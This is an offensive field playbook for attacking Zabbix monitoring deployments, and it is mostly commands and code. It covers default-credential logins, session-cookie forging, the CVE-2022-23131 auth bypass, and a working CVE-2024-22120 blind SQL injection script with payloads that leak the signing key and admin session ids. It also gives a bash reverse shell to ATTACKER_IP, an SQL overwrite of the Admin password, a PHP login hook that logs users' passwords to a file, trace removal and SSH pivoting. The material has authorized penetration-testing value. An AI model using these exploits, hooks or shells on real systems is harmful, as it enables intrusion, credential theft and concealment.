# Zabbix Field Playbook

## Service Map & Fingerprinting

| Component | Default port | Notes |
|---|---|---|
| Web frontend | 80/443 | Apache packages: `/zabbix`; Nginx packages: `/` |
| Zabbix server (trapper) | 10051/tcp | JSON body framed `ZBXD\x01` + 8-byte LE length |
| Zabbix agent | 10050/tcp | |
| Trapper framing | — | `ZBXD\x01` magic + uint64 little-endian length + UTF-8 JSON |

**When to use:** first step of any Zabbix assessment — determine which components exist and whether the frontend is on a subpath.

1. Probe ports:

```bash
nmap -sV -p 80,443,10050,10051 zabbix.example.tld
```

2. Probe the trapper handshake:

```bash
printf 'ZBXD\x01' | nc -w2 zabbix.example.tld 10051
```

3. Check frontend path variants:

```bash
for p in / /zabbix /zabbix/index.php; do echo -n "$p -> "; curl -s -o /dev/null -w '%{http_code}\n' "http://zabbix.example.tld$p"; done
```

## Default Credentials & Guest Access

**When to use:** any unauthenticated stage; fastest path to an authenticated session.

Preconditions: none; defaults may be unchanged on lab/legacy installs.

1. Try default superuser `Admin` / `zabbix` (HTTP Basic, form post, or API):

```bash
curl -s -u Admin:zabbix http://zabbix.example.tld/zabbix/api_jsonrpc.php \
 -d '{"jsonrpc":"2.0","method":"user.login","params":{"user":"Admin","password":"zabbix"},"id":1}'
```

2. Account for brute-force throttle: 5 consecutive failed logins → 30s pause. Measure login latency before concluding a lockout.

3. Guest access: disabled by default. Enabled by removing `guest` from the *Disabled* user group. Guest has no object permissions unless added to groups — check what the guest session can actually see.

```bash
curl -s -u guest:"" http://zabbix.example.tld/zabbix/api_jsonrpc.php \
 -d '{"jsonrpc":"2.0","method":"user.login","params":{"user":"guest"},"id":1}'
```

4. Enumerate the session cookie format:

```bash
curl -s -c cookies.txt -d 'name=Admin&password=zabbix&enter=Sign in&autologin=1' \
 http://zabbix.example.tld/zabbix/index.php
grep zbx_session cookies.txt
```

## zbx_session Cookie Internals

**When to use:** forging sessions offline after recovering `session_key`; reading structure before exploitation.

Affected-version layout (confirm against deployed frontend source — fields are version-specific):

| Field | Type | Notes |
|---|---|---|
| `sessionid` | string | 32-hex |
| `serverCheckResult` | bool | `true` |
| `serverCheckTime` | int | epoch seconds |
| `sign` | string | HMAC-SHA256 over canonicalized data |

Canonicalization: JSON of `data` only, keys sorted, compact separators; signed with global `session_key`; final cookie = Base64(JSON including `sign`).

1. Decode an existing cookie:

```bash
python3 -c "import base64,sys;print(base64.b64decode(open('cookies.txt').read().split('zbx_session\t')[1].strip()).decode())"
```

2. Recompute the signature and rebuild the cookie:

```bash
python3 - <<'EOF'
import base64, hmac, hashlib, json, time
key = bytes.fromhex("SESSION_KEY_HEX")
data = {"sessionid": "ADMIN_SESSIONID_HEX", "serverCheckResult": True, "serverCheckTime": int(time.time())}
sign = hmac.new(key, json.dumps(data, sort_keys=True, separators=(',', ':')).encode(), hashlib.sha256).hexdigest()
cookie = base64.b64encode(json.dumps({**data, "sign": sign}, sort_keys=True, separators=(',', ':')).encode()).decode()
print(cookie)
EOF
```

3. Validate:

```bash
curl -s -H "Cookie: zbx_session=$COOKIE" 'http://zabbix.example.tld/zabbix.php?action=dashboard.view' | head -40
```

## Unsigned Session Fields (CVE-2022-23131)

**When to use:** auth bypass when the frontend trusts session keys without `checkSign()`.

Affected versions: fixed in 6.0.0beta2, 5.4.9, 5.0.19, 4.0.37. Precondition: SAML enabled (off by default) for the SSO path; other unchecked session keys may exist in any vulnerable build.

1. Decode `zbx_session` to JSON.
2. Inject the unchecked field, e.g. `saml_data.username_attribute` = `Admin`.
3. Re-encode (Base64 of the JSON) — signature is irrelevant because the field is never verified.
4. Request the consumer endpoint:

```bash
curl -s -H "Cookie: zbx_session=$FORGED" 'http://zabbix.example.tld/zabbix/index_sso.php' -D - | head -30
```

5. During code review, grep the frontend for session reads that omit `checkSign()`.

## CVE-2024-22120 — Time-Based Blind SQLi in Server Audit Log

**When to use:** authenticated low/mid-privilege foothold → escalate to Admin cookie.

Affected: 6.0.0–6.0.27, 6.4.0–6.4.12, 7.0.0alpha1–7.0.0beta1. Fixed in 6.0.28rc1, 6.4.13rc1, 7.0.0beta2.

Mechanism: `clientip` of a script-execution request reaches the audit-log INSERT unsanitized → conditional SQL injection, observable as response delay.

Prerequisites (all required):

| Prereq | How to obtain | Notes |
|---|---|---|
| `sid` | Decode the authenticated user's `zbx_session` | guest session only works if guest has the needed access |
| `hostid` | Frontend request on Monitoring → Hosts | lab values (e.g. `10084`) are not universal |
| `scriptid` | Menu/frontend request listing scripts | lab values (e.g. `1`) are not universal |
| Script authorization | Must match user group, host group, host-access requirement, scope | no audit row → no timing signal |
| Privileged role | Vendor says high privileges; NVD says low | test the actual role |

1. Confirm the vulnerable build:

```bash
curl -s http://zabbix.example.tld/zabbix/CHANGELOG | head -5
```

2. Build the framed trapper message and fire it:

```bash
python3 - <<'EOF'
import json, socket, struct, sys
host, port = "zabbix.example.tld", 10051
body = json.dumps({
  "request": "command",
  "sid": "SESSIONID",
  "scriptid": "1",
  "clientip": "' + (SQL_PAYLOAD) + '",
  "hostid": "10084"
}).encode()
s = socket.create_connection((host, port))
s.sendall(b"ZBXD\x01" + struct.pack("<Q", len(body)) + body)
print(s.recv(4096))
EOF
```

3. Leak `config.session_key` character by character (MySQL-compatible syntax; adjust for target DB):

```
(select CASE WHEN (ascii(substr((select session_key from config),{pos},1))={ord}) THEN sleep({T_TRUE}) ELSE sleep({T_FALSE}) END)
```

4. Leak an administrative session id from `sessions` (`userid=1` is lab-specific):

```
(select CASE WHEN (ascii(substr((select sessionid from sessions where userid=1 limit 1),{pos},1))={ord}) THEN sleep({T_TRUE}) ELSE sleep({T_FALSE}) END)
```

5. Timing parameters:

| Setting | Value |
|---|---|
| Charset | 32 hex chars `[0-9a-f]` |
| `T_TRUE` | 10 s |
| `T_FALSE` | 1 s |
| Metric | wall-clock delta per request |
| Order | test known-likely ord values first (48–57, 97–102) |

6. Reuse the recovered key + sessionid to forge the Admin cookie (see `zbx_session Cookie Internals`) and verify:

```bash
curl -s -H "Cookie: zbx_session=$COOKIE" 'http://zabbix.example.tld/zabbix.php?action=dashboard.view' | grep -i -m5 'Admin\|logout'
```

7. Cache the recovered admin session only while it remains valid; re-check with a dashboard request before relying on it.

## RCE via Script Execution (post-Admin)

**When to use:** Admin obtained, need OS code execution on a monitored host.

Preconditions (all must hold):

| Requirement | Detail |
|---|---|
| Script rights | Ability to create/run a global script of the right type |
| Execute on target | Enabled for the script and host |
| Component permission | Agent: `AllowKey=system.run[...]` in the agent config; Proxy: remote-command setting enabled |
| Zabbix 7.0 | `EnableGlobalScripts=0` by default → server-side global scripts blocked unless changed |

1. Confirm execution context with a benign script:

```
id
```

2. Reverse shell:

```
bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1'
```

3. TTY upgrade on Linux:

```
script /dev/null -c bash
```

then on the attacker terminal: `Ctrl+Z`, `stty raw -echo; fg`, `reset`.

4. Expect the process to run as the `zabbix` OS account on Linux.

## Database-Level Account Reset (destructive)

**When to use:** DB write access already obtained; Admin password reset is the fallback.

Preconditions: direct DB write access; `users.passwd` bcrypt column; MFA/HTTP auth may still block login afterwards.

1. Back up the row first:

```sql
SELECT userid, username, passwd FROM users WHERE username='Admin';
```

2. Set a known bcrypt hash:

```sql
UPDATE users SET passwd='$2a$10$ZXIvHAEP2ZM.dLXTm6uPHOMVlARXX7cqjbhM6Fn0cANzkCQBWpMrS' WHERE username='Admin';
```

3. Prefer creating a temporary, audited recovery account through supported admin procedures instead of overwriting `Admin`.

## Credential Capture via Login Hook (post-exploitation)

**When to use:** file write on the web server; need valid credentials of other users.

Preconditions: write access to the frontend PHP; explicit authorization; restore the file immediately.

1. Back up the original file.

```bash
cp /usr/share/zabbix/index.php /usr/share/zabbix/index.php.bak
```

2. Patch the form-login branch in `/usr/share/zabbix/index.php` (paths differ per package/version):

```php
// login via form
if (hasRequest('enter') && CWebUser::login(getRequest('name', ZBX_GUEST_USER), getRequest('password', ''))) {
$user = $_POST['name'] ?? '??';
$password = $_POST['password'] ?? '??';
$f = fopen('/dev/shm/creds.txt','a+'); fputs($f, "$user:$password\n"); fclose($f);
CSessionHelper::set('sessionid', CWebUser::$data['sessionid']);
}
```

3. Let users authenticate normally, then collect:

```bash
cat /dev/shm/creds.txt
```

4. Restore and remove traces:

```bash
cp /usr/share/zabbix/index.php.bak /usr/share/zabbix/index.php
rm -f /dev/shm/creds.txt
```

## SSH Pivoting to Internal Services

**When to use:** compromised account with SSH key auth; need to reach loopback-only services (e.g. CI on 8111).

Preconditions: key-based auth accepted, `AllowTcpForwarding` not disabled, no `DisableForwarding`, `PermitOpen` permits the target, PAM/nologin shell does not block. Verify the policy rather than assuming.

1. Check forwarding policy:

```bash
ssh -i key user@host 'cat /etc/ssh/sshd_config | grep -Ei "allowtcpforwarding|disableforwarding|permitopen"'
```

2. Forward:

```bash
ssh -i key user@host -N -L 8111:127.0.0.1:8111
```

3. For CI servers, distinguish layers: permission to edit/run a build vs. the OS account of the build agent. A privileged CI server process alone does not prove a controllable build runs as root.

## Operational Pitfalls

| Pitfall | Mitigation |
|---|---|
| `scriptid` not authorized for the role | Verify script list for the current user; no audit row → no timing signal |
| Guest access assumed to imply script rights | Guest has no object permissions by default |
| Timing attack too slow | `T_TRUE=10`, `T_FALSE=1`, cache recovered values |
| Unframed JSON to 10051 | Prepend `ZBXD\x01` + 8-byte LE length |
| Admin UI ≠ RCE | Check script rights, `Execute on target`, `AllowKey`, `EnableGlobalScripts` |
| Throttled logins misread as lockout | 5 fails → 30 s pause; measure timing |
| Destructive DB reset | Back up the row; expect MFA/external auth as a further barrier |
